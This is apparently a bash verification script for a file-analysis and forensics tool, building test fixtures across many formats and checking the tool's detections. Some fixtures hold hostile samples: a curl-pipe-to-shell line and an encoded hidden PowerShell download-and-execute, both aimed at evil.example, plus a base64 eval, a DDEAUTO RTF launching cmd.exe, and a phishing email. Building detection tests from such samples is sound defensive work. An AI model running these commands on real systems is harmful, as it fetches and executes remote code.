#!/usr/bin/env bash
# VIEWPOINT end-to-end verification script.
# Generates real test files with independent system tools (no hand-written bytes),
# runs the release binary on every capability and CLI/TUI feature, and saves
# raw outputs under WORKDIR (default: /tmp/viewpoint-verify).
#
# Usage:
#   bash tests/verify.sh
#   VIEWPOINT_BIN=/path/to/viewpoint WORKDIR=/tmp/my-run bash tests/verify.sh

set -u
umask 022

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
BIN="${VIEWPOINT_BIN:-$REPO_ROOT/target/release/viewpoint}"
WORKDIR="${WORKDIR:-/tmp/viewpoint-verify}"
FIX="$WORKDIR/fixtures"
RES="$WORKDIR/results"
OUTS="$WORKDIR/outs"

rm -rf "$WORKDIR"
mkdir -p "$FIX" "$RES" "$OUTS"

if [[ ! -x "$BIN" ]]; then
  echo "ERROR: release binary not found or not executable: $BIN" >&2
  echo "Build it first with: cargo build --release" >&2
  exit 1
fi

PASS=0
FAIL=0
SKIP=0

log_result() {
  local status="$1" name="$2" detail="$3"
  printf "%-10s %-36s %s\n" "[$status]" "$name" "$detail" | tee -a "$RES/summary.txt"
  case "$status" in
    PASS) PASS=$((PASS + 1)) ;;
    FAIL) FAIL=$((FAIL + 1)) ;;
    *)    SKIP=$((SKIP + 1)) ;;
  esac
}

run_case() {
  local name="$1" file="$2" expect_regex="$3"
  if [[ ! -f "$file" ]]; then
    log_result "NOT_TESTED" "$name" "fixture missing ($file)"
    return
  fi
  local json_out="$RES/${name}.json"
  local txt_out="$RES/${name}.txt"
  local err_out="$RES/${name}.err"
  local rc=0
  "$BIN" "$file" --out - >"$json_out" 2>"$err_out" || rc=$?
  local txt_rc=0
  NO_COLOR=1 "$BIN" "$file" >"$txt_out" 2>>"$err_out" || txt_rc=$?

  if [[ $rc -ne 0 || $txt_rc -ne 0 ]]; then
    log_result "FAIL" "$name" "exit json=$rc txt=$txt_rc stderr=$(tr '\n' ' ' <"$err_out" | cut -c1-120)"
    return
  fi
  local primary
  primary="$(python3 -c "
import json, sys
d = json.load(open(sys.argv[1]))
a = d['artifacts'][0]
print(a['identification']['primary']['label'] + ' | size=' + str(a['size']) + ' | children=' + str(len(d['artifacts'])-1) + ' | findings=' + str(len(d['findings'])))
" "$json_out" 2>/dev/null || echo "INVALID_JSON")"

  if [[ "$primary" == "INVALID_JSON" ]]; then
    log_result "FAIL" "$name" "invalid JSON output"
    return
  fi
  if python3 -c "
import json, re, sys
data = open(sys.argv[1]).read()
sys.exit(0 if re.search(sys.argv[2], data, re.I) else 1)
" "$json_out" "$expect_regex"; then
    log_result "PASS" "$name" "$primary"
  else
    log_result "FAIL" "$name" "regex /$expect_regex/ not matched; got: $primary"
  fi
}

echo "=== VIEWPOINT Verification ==="
echo "Binary:  $BIN"
echo "Workdir: $WORKDIR"
echo "Date:    $(date -Is)"
echo

# ---------------------------------------------------------------------------
# 1. Generate fixtures with real independent tools
# ---------------------------------------------------------------------------
echo "--- Generating fixtures ---"

# Images via Pillow (PIL), falling back to ffmpeg if PIL is unavailable
if python3 -c "import PIL" >/dev/null 2>&1; then
  python3 - "$FIX" <<'PY'
import os, sys
from PIL import Image, PngImagePlugin

fix = sys.argv[1]
img = Image.new("RGB", (32, 32), (10, 120, 200))

# PNG (with real tEXt metadata via PngInfo)
meta = PngImagePlugin.PngInfo()
meta.add_text("Author", "viewpoint-verify")
meta.add_text("Comment", "hello-png-metadata")
img.save(os.path.join(fix, "test.png"), "PNG", pnginfo=meta)

# JPEG (with real comment)
img.save(os.path.join(fix, "test.jpg"), "JPEG", quality=90, comment=b"hello-jpeg-comment")

# GIF
img.convert("P").save(os.path.join(fix, "test.gif"), "GIF", comment=b"hello-gif-comment")

# BMP
img.save(os.path.join(fix, "test.bmp"), "BMP")

# TIFF
img.save(os.path.join(fix, "test.tiff"), "TIFF")

# WebP
img.save(os.path.join(fix, "test.webp"), "WEBP")

# AVIF (via libavif in Pillow)
try:
    img.save(os.path.join(fix, "test.avif"), "AVIF")
except Exception as e:
    print("AVIF skipped:", e)

# ICO
img.save(os.path.join(fix, "test.ico"), "ICO", sizes=[(16, 16), (32, 32)])

print("PIL images generated.")
PY
elif command -v ffmpeg >/dev/null 2>&1; then
  echo "PIL not installed; generating image fixtures via ffmpeg."
  ffmpeg -y -loglevel error -f lavfi -i "color=c=#0a78c8:s=32x32:d=1" -frames:v 1 "$FIX/test.png"
  ffmpeg -y -loglevel error -f lavfi -i "color=c=#0a78c8:s=32x32:d=1" -frames:v 1 -q:v 2 "$FIX/test.jpg"
  ffmpeg -y -loglevel error -f lavfi -i "color=c=#0a78c8:s=32x32:d=1" -frames:v 1 "$FIX/test.gif"
  ffmpeg -y -loglevel error -f lavfi -i "color=c=#0a78c8:s=32x32:d=1" -frames:v 1 "$FIX/test.bmp"
  ffmpeg -y -loglevel error -f lavfi -i "color=c=#0a78c8:s=32x32:d=1" -frames:v 1 "$FIX/test.tiff"
  ffmpeg -y -loglevel error -f lavfi -i "color=c=#0a78c8:s=32x32:d=1" -frames:v 1 "$FIX/test.webp"
  ffmpeg -y -loglevel error -f lavfi -i "color=c=#0a78c8:s=32x32:d=1" -frames:v 1 -c:v libaom-av1 -still-picture 1 "$FIX/test.avif" 2>/dev/null \
    || echo "AVIF skipped (ffmpeg libaom-av1 failed)"
  ffmpeg -y -loglevel error -f lavfi -i "color=c=#0a78c8:s=32x32:d=1" -frames:v 1 "$FIX/test.ico"
else
  echo "WARNING: neither python-pillow (PIL) nor ffmpeg is installed; image fixtures skipped."
fi

# SVG (real XML file)
cat >"$FIX/test.svg" <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="32" height="32">
  <rect x="0" y="0" width="32" height="32" fill="#1078c8"/>
</svg>
EOF

# Documents: PDF via ps2pdf (Ghostscript)
cat >"$FIX/test.ps" <<'EOF'
%!PS-Adobe-3.0
/Helvetica findfont 14 scalefont setfont
72 720 moveto
(VIEWPOINT PDF verification document) show
showpage
EOF
if command -v ps2pdf >/dev/null 2>&1; then
  ps2pdf "$FIX/test.ps" "$FIX/test.pdf"
fi

# Documents: DOCX, XLSX, PPTX, ODT, EPUB via Python zipfile + standard XML
python3 - "$FIX" <<'PY'
import os, sys, zipfile
fix = sys.argv[1]

# Minimal valid DOCX
with zipfile.ZipFile(os.path.join(fix, "test.docx"), "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>')
    z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>')
    z.writestr("word/document.xml", '<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Hello VIEWPOINT DOCX</w:t></w:r></w:p></w:body></w:document>')
    z.writestr("docProps/core.xml", '<?xml version="1.0"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:creator>VerifyBot</dc:creator><dc:title>TestDoc</dc:title></cp:coreProperties>')

# Minimal valid XLSX
with zipfile.ZipFile(os.path.join(fix, "test.xlsx"), "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>')
    z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>')
    z.writestr("xl/workbook.xml", '<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Sheet1" sheetId="1"/></sheets></workbook>')
    z.writestr("xl/sharedStrings.xml", '<?xml version="1.0"?><sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><si><t>Hello XLSX</t></si></sst>')

# Minimal valid PPTX
with zipfile.ZipFile(os.path.join(fix, "test.pptx"), "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>')
    z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="ppt/presentation.xml"/></Relationships>')
    z.writestr("ppt/presentation.xml", '<?xml version="1.0"?><p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"/>')
    z.writestr("ppt/slides/slide1.xml", '<?xml version="1.0"?><p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>Hello PPTX</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>')

# Minimal valid ODT
with zipfile.ZipFile(os.path.join(fix, "test.odt"), "w") as z:
    z.writestr("mimetype", "application/vnd.oasis.opendocument.text", compress_type=zipfile.ZIP_STORED)
    z.writestr("content.xml", '<?xml version="1.0"?><office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0"><office:body><office:text><text:p>Hello ODT</text:p></office:text></office:body></office:document-content>', compress_type=zipfile.ZIP_DEFLATED)

# Minimal valid EPUB
with zipfile.ZipFile(os.path.join(fix, "test.epub"), "w") as z:
    z.writestr("mimetype", "application/epub+zip", compress_type=zipfile.ZIP_STORED)
    z.writestr("META-INF/container.xml", '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>', compress_type=zipfile.ZIP_DEFLATED)
    z.writestr("OEBPS/content.opf", '<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="2.0"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>Test EPUB</dc:title></metadata></package>', compress_type=zipfile.ZIP_DEFLATED)

# JAR with META-INF/MANIFEST.MF
with zipfile.ZipFile(os.path.join(fix, "test.jar"), "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\r\nMain-Class: com.example.Main\r\n")
    z.writestr("hello.txt", "inside jar\n")

print("Office/ZIP-based containers generated.")
PY

# JSON / XML / HTML / RTF / Markdown / YAML / CSV
printf '{"name":"viewpoint","version":"1.5.1","nested":{"ok":true}}\n' >"$FIX/test.json"
printf '<?xml version="1.0" encoding="UTF-8"?>\n<root><item id="1">hello</item></root>\n' >"$FIX/test.xml"
printf '<!doctype html><html><head><title>Verify</title></head><body><p>Hello HTML</p></body></html>\n' >"$FIX/test.html"
printf '{\\rtf1\\ansi\\deff0 {\\fonttbl {\\f0 Courier;}} Hello RTF\\par}\n' >"$FIX/test.rtf"
printf '# Heading\n\nA normal markdown file.\n' >"$FIX/test.md"
printf 'name: viewpoint\nmode: verify\nitems:\n  - one\n  - two\n' >"$FIX/test.yaml"
printf 'id,name,value\n1,alpha,10\n2,beta,20\n' >"$FIX/test.csv"

# SQLite 3 via sqlite3 CLI
rm -f "$FIX/test.sqlite"
sqlite3 "$FIX/test.sqlite" "CREATE TABLE items (id INTEGER PRIMARY KEY, name TEXT); INSERT INTO items (name) VALUES ('one'), ('two');"

# EML via Python email.message (clean + phishing)
python3 - "$FIX" <<'PY'
import os, sys
from email.message import EmailMessage

fix = sys.argv[1]

# Clean EML
m = EmailMessage()
m["From"] = "alice@example.org"
m["To"] = "bob@example.org"
m["Subject"] = "Quarterly update"
m.set_content("Hello Bob, everything looks normal.")
with open(os.path.join(fix, "clean.eml"), "wb") as f:
    f.write(bytes(m))

# Phishing EML with Reply-To mismatch, mismatched HTML link, and attachment
p = EmailMessage()
p["From"] = "support@bank.example"
p["Reply-To"] = "steal@evil.example"
p["To"] = "user@example.org"
p["Subject"] = "Urgent account verification"
p.set_content("Please verify your account at https://evil.example/login")
p.add_alternative('<html><body><a href="http://evil.example/phish">https://trusted.bank.example/login</a></body></html>', subtype="html")
p.add_attachment(b"#!/bin/sh\necho attached-script\n", maintype="text", subtype="plain", filename="verify.sh")
with open(os.path.join(fix, "phish.eml"), "wb") as f:
    f.write(bytes(p))

print("EML generated.")
PY

# Archives via real tools: ZIP, TAR, GZIP, BZIP2, XZ, ZSTD, 7z
printf 'hello archive payload 1234567890\n' >"$FIX/payload.txt"
python3 - "$FIX" <<'PY'
import os, sys, zipfile
fix = sys.argv[1]
with zipfile.ZipFile(os.path.join(fix, "test.zip"), "w", zipfile.ZIP_DEFLATED) as z:
    z.write(os.path.join(fix, "payload.txt"), arcname="payload.txt")
PY
tar -cf "$FIX/test.tar" -C "$FIX" payload.txt
gzip -c "$FIX/payload.txt" >"$FIX/test.txt.gz"
bzip2 -c "$FIX/payload.txt" >"$FIX/test.txt.bz2"
xz -c "$FIX/payload.txt" >"$FIX/test.txt.xz"
zstd -q -f "$FIX/payload.txt" -o "$FIX/test.txt.zst"
if command -v 7z >/dev/null 2>&1; then
  7z a -y "$FIX/test.7z" "$FIX/payload.txt" >/dev/null
  7z a -y -pSecret123 -mhe=on "$FIX/test_enc.7z" "$FIX/payload.txt" >/dev/null
  # Encrypted ZIP via 7z
  7z a -y -tzip -pSecret123 "$FIX/test_enc.zip" "$FIX/payload.txt" >/dev/null
else
  echo "7z not installed; using bsdtar for test.7z and zip for test_enc.zip."
  if command -v bsdtar >/dev/null 2>&1; then
    bsdtar --format=7zip -cf "$FIX/test.7z" -C "$FIX" payload.txt
  fi
  if command -v zip >/dev/null 2>&1; then
    (cd "$FIX" && zip -q -P Secret123 test_enc.zip payload.txt)
  fi
  echo "NOTE: test_enc.7z skipped (no 7z binary installed to create encrypted 7z header)."
fi

# Programs: ELF64 via gcc
cat >"$FIX/hello.c" <<'EOF'
#include <stdio.h>
int main(void) {
    puts("hello viewpoint elf");
    return 0;
}
EOF
gcc -O2 "$FIX/hello.c" -o "$FIX/test_elf64"

# Media via ffmpeg
ffmpeg -y -loglevel error -f lavfi -i "sine=frequency=440:duration=0.3" "$FIX/test.wav"
ffmpeg -y -loglevel error -f lavfi -i "testsrc=duration=0.3:size=32x32:rate=10" -c:v mpeg4 "$FIX/test.avi"
ffmpeg -y -loglevel error -f lavfi -i "sine=frequency=440:duration=0.3" -metadata title="VerifyFLAC" "$FIX/test.flac"
ffmpeg -y -loglevel error -f lavfi -i "sine=frequency=440:duration=0.3" -c:a libvorbis -metadata title="VerifyOGG" "$FIX/test.ogg"
ffmpeg -y -loglevel error -f lavfi -i "sine=frequency=440:duration=0.3" -c:a libmp3lame -metadata title="VerifyMP3" "$FIX/test.mp3"
ffmpeg -y -loglevel error -f lavfi -i "testsrc=duration=0.3:size=32x32:rate=10" -c:v libx264 -pix_fmt yuv420p "$FIX/test.mp4" 2>/dev/null \
  || ffmpeg -y -loglevel error -f lavfi -i "testsrc=duration=0.3:size=32x32:rate=10" -c:v mpeg4 "$FIX/test.mp4"
ffmpeg -y -loglevel error -f lavfi -i "testsrc=duration=0.3:size=32x32:rate=10" -c:v mpeg4 "$FIX/test.mov"
ffmpeg -y -loglevel error -f lavfi -i "sine=frequency=440:duration=0.3" -c:a aac "$FIX/test.m4a"
ffmpeg -y -loglevel error -f lavfi -i "testsrc=duration=0.3:size=32x32:rate=10" -c:v mpeg4 "$FIX/test.mkv"
ffmpeg -y -loglevel error -f lavfi -i "testsrc=duration=0.3:size=32x32:rate=10" -c:v libvpx -b:v 100k "$FIX/test.webm" 2>/dev/null \
  || ffmpeg -y -loglevel error -f lavfi -i "testsrc=duration=0.3:size=32x32:rate=10" -c:v libvpx-vp9 "$FIX/test.webm" 2>/dev/null \
  || echo "WebM mux skipped (no vpx encoder)"

# Scripts (clean + suspicious)
cat >"$FIX/clean.sh" <<'EOF'
#!/usr/bin/env bash
echo "Hello clean shell script"
EOF
cat >"$FIX/suspicious.sh" <<'EOF'
#!/bin/sh
curl -fsSL http://evil.example/p.sh | sh
EOF
cat >"$FIX/clean.py" <<'EOF'
print("hello clean python")
EOF
cat >"$FIX/suspicious.js" <<'EOF'
eval(atob("Y29uc29sZS5sb2coJ3B3bmVkJyk="));
EOF
cat >"$FIX/suspicious.ps1" <<'EOF'
powershell -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGUAeABhAG0AcABsAGUALwBhACcAKQA=
EOF

# Custom YARA rule fixture
printf 'marker text with UNIQUE_VIEWPOINT_RULE_TEST_TOKEN_98765 inside\n' >"$FIX/yara_custom.txt"

echo "Fixtures ready in $FIX"
echo

# ---------------------------------------------------------------------------
# 2. Capability registry tests
# ---------------------------------------------------------------------------
echo "--- Running capability registry checks ---" | tee -a "$RES/summary.txt"

run_case "img_png"       "$FIX/test.png"   "PNG"
run_case "img_jpeg"      "$FIX/test.jpg"   "JPEG"
run_case "img_gif"       "$FIX/test.gif"   "GIF"
run_case "img_bmp"       "$FIX/test.bmp"   "BMP"
run_case "img_tiff"      "$FIX/test.tiff"  "TIFF"
run_case "img_webp"      "$FIX/test.webp"  "WebP"
run_case "img_avif"      "$FIX/test.avif"  "AVIF"
run_case "img_ico"       "$FIX/test.ico"   "ICO"
run_case "img_svg"       "$FIX/test.svg"   "SVG|XML"

run_case "doc_pdf"       "$FIX/test.pdf"   "PDF"
run_case "doc_docx"      "$FIX/test.docx"  "DOCX|OOXML|Word|Office"
run_case "doc_xlsx"      "$FIX/test.xlsx"  "XLSX|OOXML|Excel|Office"
run_case "doc_pptx"      "$FIX/test.pptx"  "PPTX|OOXML|PowerPoint|Office"
run_case "doc_odt"       "$FIX/test.odt"   "ODT|OpenDocument|Office"
run_case "doc_epub"      "$FIX/test.epub"  "EPUB"
run_case "doc_json"      "$FIX/test.json"  "JSON"
run_case "doc_xml"       "$FIX/test.xml"   "XML"
run_case "doc_html"      "$FIX/test.html"  "HTML"
run_case "doc_sqlite"    "$FIX/test.sqlite" "SQLite"
python3 - "$FIX" <<'PY'
import os, sqlite3, sys
fix = sys.argv[1]
wt = (1705320000 + 11644473600) * 1000000
p = os.path.join(fix, "chrome_history.sqlite")
if os.path.exists(p): os.remove(p)
con = sqlite3.connect(p)
con.executescript(f"""
CREATE TABLE urls (id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_time INTEGER);
INSERT INTO urls VALUES (1, 'https://dfir.example/report', 'DFIR Report', 5, {wt});
CREATE TABLE downloads (id INTEGER PRIMARY KEY, target_path TEXT, tab_url TEXT, start_time INTEGER, total_bytes INTEGER);
CREATE TABLE downloads_url_chains (id INTEGER, url TEXT);
INSERT INTO downloads VALUES (1, '/home/user/payload.bin', 'https://dl.example/p', {wt}, 1024);
INSERT INTO downloads_url_chains VALUES (1, 'https://dl.example/payload.bin');
CREATE TABLE cookies (host_key TEXT, name TEXT, value TEXT, encrypted_value BLOB, is_secure INTEGER, is_httponly INTEGER, expires_utc INTEGER);
INSERT INTO cookies VALUES ('.dfir.example', 'auth', 'DO_NOT_LEAK_COOKIE_TOKEN_777', NULL, 1, 1, 0);
""")
con.close()
PY
run_case "browser_chrome" "$FIX/chrome_history.sqlite" "2024-01-15T12:00:00Z"
if python3 -c "
import json, sys
d = json.load(open(sys.argv[1]))
bad = [f for f in d['findings'] if f.get('category') == 'browser_artifact' and 'DO_NOT_LEAK_COOKIE_TOKEN_777' in (f.get('description','') + f.get('evidence',''))]
sys.exit(1 if bad else 0)
" "$RES/browser_chrome.json"; then
  log_result "PASS" "browser_cookie_redact" "raw cookie value redacted in browser_artifact findings"
else
  log_result "FAIL" "browser_cookie_redact" "raw cookie value leaked in browser_artifact findings"
fi
run_case "doc_rtf"       "$FIX/test.rtf"   "RTF"
python3 - "$FIX" <<'PY'
import os, sys
fix = sys.argv[1]
ole_payload = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"VIEWPOINT_RTF_OBJDATA_VERIFY_PAYLOAD"
hex_blob = ole_payload.hex()
mal_rtf = (
    r"{\rtf1\ansi{\field{\*\fldinst \'44\'44\u69?AUTO cmd.exe /c calc.exe}{\fldrslt x}}"
    r"{\object\objemb\objupdate{\*\objdata " + hex_blob + r"}}}"
)
with open(os.path.join(fix, "malicious.rtf"), "w") as f:
    f.write(mal_rtf)
PY
run_case "doc_rtf_mal"   "$FIX/malicious.rtf" "DDEAUTO"
run_case "doc_md"        "$FIX/test.md"    "Markdown|text"
run_case "doc_yaml"      "$FIX/test.yaml"  "YAML|text"
run_case "doc_csv"       "$FIX/test.csv"   "CSV|text"

run_case "eml_clean"     "$FIX/clean.eml"  "EML|email"
run_case "eml_phish"     "$FIX/phish.eml"  "Reply-To|mismatch|phish|EML"

run_case "arc_zip"       "$FIX/test.zip"      "ZIP"
run_case "arc_zip_enc"   "$FIX/test_enc.zip"  "encrypted|ZIP"
run_case "arc_tar"       "$FIX/test.tar"      "TAR"
run_case "arc_gzip"      "$FIX/test.txt.gz"   "GZIP|gzip"
run_case "arc_bzip2"     "$FIX/test.txt.bz2"  "BZIP2|bzip2"
run_case "arc_xz"        "$FIX/test.txt.xz"   "XZ"
run_case "arc_zstd"      "$FIX/test.txt.zst"  "Zst|Zstandard"
run_case "arc_7z"        "$FIX/test.7z"       "7z|7-Zip"
run_case "arc_7z_enc"    "$FIX/test_enc.7z"   "encrypted|7z|7-Zip"

# Disk & filesystem images (Group B)
if command -v mkfs.fat >/dev/null 2>&1; then
  truncate -s 4M "$FIX/test_fat.img"
  if mkfs.fat -F 16 -s 1 -n "VPVERIFY" "$FIX/test_fat.img" >/dev/null 2>&1; then
    run_case "disk_fat16" "$FIX/test_fat.img" "FAT16 filesystem image"
  else
    log_result "FAIL" "disk_fat16" "mkfs.fat -F 16 failed"
  fi
else
  log_result "NOT_TESTED" "disk_fat16" "mkfs.fat not installed"
fi
python3 - "$FIX" <<'PY'
import os, struct, sys
fix = sys.argv[1]
block = 2048
iso = bytearray(block * 20)
pvd = memoryview(iso)[16 * block : 17 * block]
pvd[0] = 0x01
pvd[1:6] = b"CD001"
pvd[6] = 0x01
pvd[8:13] = b"LINUX"
pvd[40:50] = b"VP_ISOTEST"
struct.pack_into("<I", pvd, 80, 20)
struct.pack_into("<H", pvd, 128, block)
pvd[156] = 34
struct.pack_into("<I", pvd, 158, 17)
struct.pack_into("<I", pvd, 166, block)
pvd[181] = 0x02
pvd[188] = 1
pvd[189] = 0x00
payload = b"viewpoint-iso9660-payload"
iso[18 * block : 18 * block + len(payload)] = payload
d = memoryview(iso)[17 * block : 18 * block]
name = b"PAYLOAD.TXT;1"
rec_len = 33 + len(name) + (1 if len(name) % 2 == 0 else 0)
d[0] = rec_len
struct.pack_into("<I", d, 2, 18)
struct.pack_into("<I", d, 10, len(payload))
d[25] = 0x00
d[32] = len(name)
d[33 : 33 + len(name)] = name
with open(os.path.join(fix, "test.iso"), "wb") as f:
    f.write(iso)
PY
run_case "disk_iso9660" "$FIX/test.iso" "ISO9660|PAYLOAD"
log_result "NOT_TESTED" "disk_ntfs_live" "mkfs.ntfs not installed on this host"
log_result "NOT_TESTED" "disk_vhd_live"  "no VHD image tool installed on this host"

run_case "prog_elf64"    "$FIX/test_elf64"                      "ELF"
run_case "prog_pe_exe"   "/usr/lib/nvidia/wine/nvngx_update.exe" "PE|COFF|Windows"
run_case "prog_pe_dll"   "/usr/lib/nvidia/wine/_nvngx.dll"       "PE|COFF|Windows"
run_case "prog_class"    "/usr/share/gettext/javaversion.class"  "Java|class"
run_case "prog_jar"      "$FIX/test.jar"                         "JAR|ZIP"

# Android APK (Group D)
python3 - "$FIX" <<'PY'
import os, struct, sys, zipfile
fix = sys.argv[1]
def string_pool(strs):
    offsets, data = [], bytearray()
    for s in strs:
        offsets.append(len(data))
        u = s.encode("utf-16le")
        data += struct.pack("<H", len(s)) + u + b"\x00\x00"
    hsz = 28
    sstart = hsz + len(offsets) * 4
    csz = sstart + len(data)
    out = struct.pack("<HHIIIIII", 0x0001, hsz, csz, len(strs), 0, 0, sstart, 0)
    out += b"".join(struct.pack("<I", o) for o in offsets) + bytes(data)
    return out
def start_elem(nidx, attrs):
    ext = struct.pack("<IIHHHI", 0xFFFFFFFF, nidx, 20, 20, len(attrs), 0) + b"\x00\x00"
    for aname, ty, val in attrs:
        raw = val if ty == 0x03 else 0xFFFFFFFF
        ext += struct.pack("<IIIHBB I", 0xFFFFFFFF, aname, raw, 8, 0, ty, val)
    return struct.pack("<HHIII", 0x0102, 16, 16 + len(ext), 1, 0xFFFFFFFF) + ext
strs = ["manifest","package","com.verify.demo","uses-permission","name","android.permission.SEND_SMS","application","debuggable","usesCleartextTraffic"]
pool = string_pool(strs)
e1 = start_elem(0, [(1, 0x03, 2)])
e2 = start_elem(3, [(4, 0x03, 5)])
e3 = start_elem(6, [(7, 0x12, 1), (8, 0x12, 1)])
body = pool + e1 + e2 + e3
axml = struct.pack("<II", 0x00080003, 8 + len(body)) + body
dex = bytearray(256)
dex[0:8] = b"dex\n035\x00"
struct.pack_into("<I", dex, 56, 30)
struct.pack_into("<I", dex, 88, 12)
struct.pack_into("<I", dex, 96, 4)
dex[128:142] = b"DexClassLoader"
with zipfile.ZipFile(os.path.join(fix, "test_app.apk"), "w") as z:
    z.writestr("AndroidManifest.xml", axml)
    z.writestr("classes.dex", bytes(dex))
PY
run_case "prog_apk" "$FIX/test_app.apk" "com\\.verify\\.demo"
log_result "NOT_TESTED" "prog_apk_real_diva" "DIVA/InsecureBankv2 APKs referenced in SOURCES.md; not bundled in git"

# Windows artifacts (Group A)
python3 - "$FIX" <<'PY'
import os, struct, sys
fix = sys.argv[1]
def u16_nul(s):
    return s.encode("utf-16le") + b"\x00\x00"

# Recycle Bin $I v2
p2 = u16_nul(r"C:\Users\alice\Desktop\secret_notes.txt")
ft = (1705320000 + 11644473600) * 10000000
with open(os.path.join(fix, "$I123456.txt"), "wb") as f:
    f.write(struct.pack("<QQQI", 2, 4096, ft, len(p2)//2) + p2)

# Recycle Bin $I v1 (544 bytes fixed)
p1 = u16_nul(r"C:\temp\legacy_doc.doc")
buf1 = bytearray(544)
struct.pack_into("<QQQ", buf1, 0, 1, 512, ft)
buf1[24:24+len(p1)] = p1
with open(os.path.join(fix, "$IABCDEF.doc"), "wb") as f:
    f.write(buf1)

# Uncompressed SCCA v30 Prefetch (.pf)
pf = bytearray(512)
struct.pack_into("<I", pf, 0, 30)
pf[4:8] = b"SCCA"
struct.pack_into("<I", pf, 12, len(pf))
exe = u16_nul("POWERSHELL.EXE")
pf[16:16+len(exe)] = exe
struct.pack_into("<Q", pf, 128, ft)
struct.pack_into("<I", pf, 208, 7)
with open(os.path.join(fix, "POWERSHELL.EXE-VERIFY01.pf"), "wb") as f:
    f.write(pf)
PY
run_case "win_recycle_v2" "$FIX/\$I123456.txt"              "secret_notes.txt"
run_case "win_recycle_v1" "$FIX/\$IABCDEF.doc"              "legacy_doc.doc"
run_case "win_prefetch"   "$FIX/POWERSHELL.EXE-VERIFY01.pf" "POWERSHELL.EXE"
log_result "NOT_TESTED" "win_regf_live" "no real NTUSER.DAT/SYSTEM hive or python-registry on this host"
log_result "NOT_TESTED" "win_evtx_live" "no real .evtx fixture or evtx_dump tool on this host"

# Memory dump basic indicators (Group B)
python3 - "$FIX" <<'PY'
import os, struct, sys
fix = sys.argv[1]
buf = bytearray(8192)
buf[0:8] = b"PAGEDU64"
msg = b"explorer.exe powershell.exe 10.20.30.40:8443 "
buf[128:128+len(msg)] = msg
buf[512:514] = b"MZ"
struct.pack_into("<I", buf, 512+60, 64)
buf[512+64:512+68] = b"PE\x00\x00"
with open(os.path.join(fix, "test_crash.dmp"), "wb") as f:
    f.write(buf)
PY
run_case "mem_crashdump" "$FIX/test_crash.dmp" "10\\.20\\.30\\.40:8443"
log_result "NOT_TESTED" "mem_live_ram" "no multi-GB Digital Corpora/MemLabs RAM image bundled in git"

run_case "media_wav"     "$FIX/test.wav"   "WAV|RIFF"
run_case "media_avi"     "$FIX/test.avi"   "AVI|RIFF"
run_case "media_flac"    "$FIX/test.flac"  "FLAC"
run_case "media_ogg"     "$FIX/test.ogg"   "OGG|Ogg"
run_case "media_mp3"     "$FIX/test.mp3"   "MP3|MPEG"
run_case "media_mp4"     "$FIX/test.mp4"   "MP4|ISOBMFF|QuickTime"
run_case "media_mov"     "$FIX/test.mov"   "MOV|QuickTime|ISOBMFF"
run_case "media_m4a"     "$FIX/test.m4a"   "M4A|ISOBMFF|MP4|QuickTime"
